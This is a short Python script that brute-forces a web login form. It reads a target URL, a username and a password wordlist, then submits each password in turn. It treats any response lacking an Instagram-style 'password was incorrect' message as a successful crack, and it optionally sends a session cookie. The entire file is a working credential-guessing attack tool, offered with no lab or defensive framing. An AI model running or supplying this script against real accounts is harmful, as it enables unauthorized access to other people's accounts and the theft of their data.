import requests
from termcolor import colored

url = input('[+] Enter page URL: ')
username = input('[+] Enter username for the account to bruteforce: ')
passwords_file = input('[+] Enter the file that you want to use: ')
login_failed_string = 'Sorry, your password was incorrect. Please double-check your password.'
cookie_value = input('[+] Enter the cookie value(optional): ')

def cracking(username, url):
    for password in passwords:
        password = password.strip()
        print(colored(('[+] Trying: ' + password), 'red'))
        data = {'username': username, 'password': password, 'Log in': 'submit'}
        if cookie_value != '':
            response = requests.get(url, params = {'username': username, 'password': password, 'Log in': 'submit'}, cookies = {'Cookie': cookie_value})
        else:
            response = requests.post(url, data = data)
        if login_failed_string in response.content.decode():
            pass
        else:
            print(colored(f'[+] Password found for {username}: ==> {password}'))
            exit()

with open(passwords_file, 'r') as passwords:
    cracking(username, url)

print('[-] Password not found!')
